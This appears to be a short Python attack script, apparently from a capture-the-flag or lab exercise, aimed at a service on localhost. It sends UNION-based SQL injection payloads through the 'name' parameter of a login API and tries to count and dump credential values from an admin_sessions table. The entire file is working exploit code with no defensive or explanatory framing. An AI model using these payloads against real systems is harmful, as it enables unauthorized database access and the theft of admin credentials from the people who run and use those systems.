import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# The admin endpoint's HTML comment says the result is returned as plain text
# Maybe it only returns raw text for specific queries?
# Let me try with a value that matches a valid token

# First, let's try to see if any admin_sessions have data where credential is not null
n = "' UNION SELECT (SELECT count(*) FROM admin_sessions WHERE credential IS NOT NULL)--"
url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"[admin-non-null] body={body!r}")
except Exception as e:
    print(f"[admin-non-null] ERROR: {e}")

# Try to find if there's any data in admin_sessions other than slot1/slot2
n = "' UNION SELECT (SELECT group_concat(quote(credential)||','||quote(slot1)||','||quote(slot2), '|') FROM admin_sessions)--"
url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"[admin-full] body={body!r}")
except Exception as e:
    print(f"[admin-full] ERROR: {e}")

